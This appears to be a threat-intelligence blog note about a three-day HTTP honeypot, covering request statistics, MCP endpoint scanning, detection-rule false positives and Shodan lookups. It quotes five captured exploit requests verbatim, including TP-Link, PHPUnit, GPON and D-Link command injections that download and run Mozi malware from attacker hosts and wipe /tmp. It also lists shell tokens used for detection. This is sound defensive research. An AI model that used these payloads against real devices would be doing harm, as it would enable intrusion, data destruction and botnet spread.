---
type: note
title: 'Three days on port 80: 871 requests, five real RCE exploits, MCP scanners, and two false positives'
date: '2026-12-06'
updated: '2026-12-16'
summary: Seventy-five hours of exposing a non-executing HTTP decoy on port 80 captured 871 requests from 216 IPs, including five real RCE exploit payloads (TP-Link LuCI, PHPUnit, and three Mozi IoT exploits), emerging MCP server probes, and two false positives that revealed a rule-tuning gap.
techniques: [T1190, T1595, T1059]
tool: wazuh
---

## Summary

Right after [six days of exposing an unauthenticated Redis server](https://uig.me/writing/unauthenticated-redis-six-days/) produced zero exploitation attempts, I switched the same Google Cloud VM (`web01`) to a lightweight HTTP decoy on port 80 to see how quickly active web exploitation arrives.

From **2026-12-03 21:37 UTC** to **2026-12-07 00:37 UTC** (75 hours, excluding the single `HEAD /` deployment self-test at `21:37:13 UTC`), the decoy recorded **871 HTTP requests from 216 unique source IPs** with zero ingestion budget gaps. Unlike Redis, real exploitation attempts arrived within hours:

- **Five distinct real RCE exploit payloads** (TP-Link LuCI `CVE-2023-1389`, PHPUnit `CVE-2017-9841`, and three Mozi botnet router exploits via JAWS `/shell`, GPON `diag_Form`, and D-Link `HNAP1` `SOAPAction` header injection).
- **26 sensitive-file probes** targeting `.git/config` across 11 subdirectory variants and `.env` files, plus a WordPress `xmlrpc.php` `system.listMethods` probe.
- **Emerging AI infrastructure scanning**: repeated probes for `/mcp`, `/mcp/`, `/api/mcp`, and `/sse` (Model Context Protocol endpoints).
- **Two false positives on rule `100233`** (`/ignite?cmd=version` and `/psp/ps/?cmd=login`), highlighting a concrete regex tuning lesson.

## Setup and visibility

`web01` ran a small Python HTTP trap (`hp2-webtrap.py`) under an unprivileged `hp2mon` account with only `CAP_NET_BIND_SERVICE` and strict systemd sandboxing (`ProtectSystem=strict`, `NoNewPrivileges=yes`, `MemoryMax=100M`). It never executes attacker input, always returns `404 Not Found`, and logs every request as single-line JSON (method, path, query string, headers, User-Agent, and up to 2 KB of POST body) to `/var/log/hp2-web/requests.jsonl`.

Public SSH and Redis were closed, and outbound traffic remained fully blocked at both host (`nftables`) and cloud firewall layers. Wazuh decoded the JSON logs natively with custom rules `100230`–`100237` (levels 3–12) and forwarded alerts to Microsoft Sentinel every 10 minutes. During all 75 hours, the daily 20 MB upload budget was never hit, and the full Gateway archive matched Sentinel.

## Traffic breakdown

| Rule | Level | Category | Alerts | Unique IPs |
|---|---:|---|---:|---:|
| `100233` | 12 | RCE / command injection | 8 | 6 |
| `100232` | 10 | Admin / login POST probe | 1 | 1 |
| `100231` | 7 | Sensitive file / credential probe | 26 | 13 |
| `100230` | 3 | Baseline HTTP scan / recon | 836 | 199 |
| **Total** | — | **All HTTP traffic** | **871** | **216** |

By HTTP method, `GET` accounted for 855 requests (98.2%), followed by `POST` (11), `OPTIONS` (3), and `HEAD` (2).

The top paths were predictable internet background noise (`/` with 364 hits, `/favicon.ico` with 37, `/robots.txt` with 25, `/.git/config` with 12), with one notable modern addition: **`/mcp`, `/mcp/`, `/api/mcp`, and `/sse` appeared 5 times each**, showing that mass internet scanners now actively hunt for exposed Model Context Protocol (MCP) servers alongside legacy router and PHP targets.

## Five real RCE payloads captured

Six of the eight `100233` alerts were genuine remote code execution attempts (one attacker sent the same request twice in one second):

### 1. TP-Link LuCI command injection (`CVE-2023-1389`)
- **Source:** `221[.]159[.]119[.]6` (`2026-12-04 07:11:44–45 UTC`, 2 hits)
- **Request:**
  ```text
  GET /cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(wget%20http%3A//0.0.0.0/router.tplink.sh%20-O-%7Csh)
  ```
- **Observation:** Classic `CVE-2023-1389` command substitution inside the `country` parameter—except the operator left the staging host as `0[.]0[.]0[.]0`, a common sign of a misconfigured mass-exploitation script.

### 2. PHPUnit `eval-stdin.php` RCE (`CVE-2017-9841`)
- **Source:** `193[.]111[.]117[.]34` (`2026-12-04 16:56:31 UTC`)
- **Request:**
  ```text
  POST /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php
  Content-Type: text/plain

  <?php system('echo PAST752979; id'); ?>
  ```
- **Observation:** A textbook vulnerability-verification payload rather than immediate malware drop: it prints a unique marker (`PAST752979`) plus `id` so the scanner can confirm code execution before launching a second-stage payload.

### 3. JAWS Webserver RCE — Mozi botnet
- **Source:** `119[.]73[.]19[.]211` (`2026-12-04 17:09:59 UTC`, UA `Hello, world`)
- **Request:**
  ```text
  GET /shell?cd+/tmp;rm+-rf+*;wget+http://119[.]73[.]19[.]211:41694/Mozi.a;chmod+777+Mozi.a;/tmp/Mozi.a+jaws
  ```
- **Observation:** Self-propagating Mozi peer hosting `Mozi.a` directly on a high port (`41694`) of the scanning IP and wiping `/tmp` before execution.

### 4. GPON router RCE (`CVE-2018-10561` / `CVE-2018-10562`) — Mozi botnet
- **Source:** `202[.]70[.]139[.]48` (`2026-12-04 22:47:47 UTC`, UA `Hello, World`)
- **Request:**
  ```text
  POST /GponForm/diag_Form?images/

  XWebPageName=diag&diag_action=ping&wan_conlist=0&dest_host=``;wget+http://202[.]70[.]139[.]48:39138/Mozi.m+-O+->/tmp/gpon80;
  ```
- **Observation:** Auth-bypass suffix (`?images/`) paired with command injection in `dest_host` to pull `Mozi.m` from the peer's own high port (`39138`).

### 5. D-Link `HNAP1` `SOAPAction` header injection (`CVE-2015-2051`) — Mozi botnet
- **Source:** `223[.]123[.]72[.]236` (`2026-12-05 20:59:15 UTC`, empty UA)
- **Request:**
  ```text
  POST /HNAP1/
  Content-Type: text/xml; charset="utf-8"
  SOAPAction: http://purenetworks.com/HNAP1/`cd /tmp && rm -rf * && wget http://223[.]123[.]72[.]236:35174/Mozi.m && chmod 777 /tmp/Mozi.m && /tmp/Mozi.m`
  ```
- **Observation:** The entire payload lives inside the `SOAPAction` HTTP header while the URL and body look benign. Detection rules that inspect only URI and POST body miss this attack completely.

## Sensitive file and CMS probing

All 26 `100231` alerts targeted exposed source-control metadata or environment secrets:
- **`.git/config` (21 hits):** 12 at root (`/.git/config`) plus systematic subdirectory enumeration across `/app/`, `/api/`, `/backend/`, `/dev/`, `/src/`, `/www/`, `/web/`, `/admin/`, and `/public/`.
- **`.env` (5 hits):** `/.env` (4) and `/.env.local` (1).

The single `100232` alert (`45[.]198[.]224[.]70`, UA `wpxmlrpc-scan/1.0.0`) sent an XML-RPC `system.listMethods` call to `/xmlrpc.php` to fingerprint WordPress amplification and credential-stuffing methods (`wp.getUsersBlogs`, `system.multicall`).

## Detection tuning: two false positives on rule `100233`

The remaining two `100233` alerts came from `172[.]234[.]207[.]202` two seconds apart on `2026-12-06 22:57 UTC`:

```text
GET /ignite?cmd=version
GET /psp/ps/?cmd=login
```

Both matched the `cmd=` sub-pattern inside `100233`. In context, however, `cmd=version` is an Apache Ignite REST API version check and `cmd=login` is a PeopleSoft login endpoint—reconnaissance, not command injection.

**Tuning takeaway:** Matching bare `cmd=` in web logs produces avoidable high-severity noise. A sharper rule requires `cmd=` to be paired with shell metacharacters or execution tokens (`;`, `|`, `` ` ``, `$(`, `wget`, `curl`, `sh`, `bash`, `id`, `whoami`, `cat`)—keeping level 12 reserved for genuine execution payloads while routing benign `cmd=version` / `cmd=login` probes to low-severity recon.

## External context addendum (Shodan, 2026-12-16)

> **Post-publication addendum (queried 2026-12-16T23:05Z via Shodan).** All lookups below were passive (`GET /shodan/host/count` and `GET /shodan/host/{ip}?history=true`; no active scans were submitted). Host records are checked against `2026-12-01`–`2026-12-08`, and captures outside that window are marked explicitly.

### 1. Source IP profiles (7 published IPs)

Excluding the misconfigured `0[.]0[.]0[.]0` placeholder, **3 of 7** named source IPs returned Shodan records (`200`) and **4 of 7** were not indexed (`404`):

| IP (defanged) | Role in Exp 4 | CC / ASN / Provider | Tags (hist) | Shodan status & key banners (vs. Dec 1–8 window) |
|---|---|---|---|---|
| `221[.]159[.]119[.]6` | RCE #1: TP-Link LuCI (`CVE-2023-1389`) | — | — | `404` (not indexed) |
| `193[.]111[.]117[.]34` | RCE #2: PHPUnit (`CVE-2017-9841`) | US / `AS207043` DEDIK SERVICES LIMITED | `eol-product`, `pqc` | **In window (1 hit, Dec 1):** `7443/tcp` `SimpleHTTP/0.6 Python/3.14.4` (HTTP 404; seen Nov 29–Dec 14); also `22/tcp` `OpenSSH/10.2p1` Ubuntu (Dec 14). Older stale Oct–Nov web apps on `80/3001/3100` predated the probe by a month or more and are omitted |
| `119[.]73[.]19[.]211` | RCE #3: Mozi JAWS `/shell` | — | — | `404` (not indexed) |
| `202[.]70[.]139[.]48` | RCE #4: Mozi GPON `diag_Form` | — | — | `404` (not indexed) |
| `223[.]123[.]72[.]236` | RCE #5: Mozi D-Link `HNAP1` | — | — | `404` (not indexed) |
| `45[.]198[.]224[.]70` | `100232`: WordPress `xmlrpc.php` scan | IN / `AS215925` VPSVAULTHOST | `scanner` | **Pre-incident (last seen Nov 18, 0 in window):** `22/tcp` `OpenSSH/9.6p1` Ubuntu |
| `172[.]234[.]207[.]202` | `100233` FP: `/ignite` & `/psp` probes | US / `AS63949` Linode | `cdn`, `cloud`, `pqc` | **Post-window (last seen Dec 15, 0 in window):** `22/tcp` `OpenSSH/8.9p1` Ubuntu (consistent Sep 27–Dec 15) |

### 2. Macro context and scanner-fleet checks

- **Clean split between IoT peers and VPS/cloud senders.** All three Mozi peers and the TP-Link LuCI sender returned `404` (consistent with consumer/dynamic IoT addresses without permanently indexed services, or short-lived high-port payload listeners). By contrast, all three non-IoT senders (PHPUnit, WordPress XML-RPC, and the two `cmd=` false positives) came from VPS/cloud providers (`AS207043`, `AS215925` tagged `scanner`, and `AS63949` Linode). The PHPUnit verifier (`193[.]111[.]117[.]34`) exposed a Python `SimpleHTTP/0.6` listener on `7443/tcp` three days before probing `web01`—typical of lightweight operator/staging tooling.
- **GPON macro exposure (`2026-12-16` snapshot):** Against **59,500,235** hosts matching `port:80`, the query `port:80 http.html:"GponForm"` returned **66,795** indexed hosts globally, **66,274 (99.2%)** of them in a single country (`KZ`), followed by `ES` (381, 0.6%). *(Caveat: matching `GponForm` in HTML indicates the login path string, not proof that a host is unpatched for `CVE-2018-10561`/`CVE-2018-10562`. Note also that Shodan's `dev`-tier `/shodan/host/count` returned `0` for restricted `vuln:` filters such as `CVE-2023-1389` and `CVE-2017-9841`.)*
- **MCP/SSE probes and victim index check:** All 20 `/mcp`, `/mcp/`, `/api/mcp`, and `/sse` probes in this experiment came from 4 IPs declaring the User-Agent `Infrawatch/1.0` (`infrawat[.]ch`; individual IPs omitted); **0/4** were indexed in Shodan (typical of outbound-only scanning nodes). As confirmed during the follow-up check on the [Docker 2375 experiment](https://uig.me/writing/docker-api-2375-eight-days/), the shared ephemeral IP used by `web01` across both experiments (withheld) returned **`404`** in Shodan—meaning all 216 HTTP sources found port 80 without Shodan indexing it.

## Takeaways

1. **Port 80 draws active exploitation immediately.** Compared to six quiet days on unauthenticated Redis, an HTTP decoy on the same IP attracted five distinct RCE exploit families within 48 hours.
2. **Header logging is non-negotiable.** Without logging raw HTTP headers, the D-Link `HNAP1` `SOAPAction` command injection would have looked like an empty `POST /HNAP1/`.
3. **Old IoT CVEs never die—and new AI targets are already in the scanner rotation.** Decade-old router exploits (`CVE-2015-2051`, `CVE-2018-10561`) still dominate automated RCE volume via Mozi, right next to 2026-era `/mcp` and `/sse` scans.
4. **Always validate high-severity rules against real noise.** Even in a 75-hour capture, 2 of 8 level-12 alerts were reconnaissance false positives on `cmd=`, directly informing tighter detection logic.
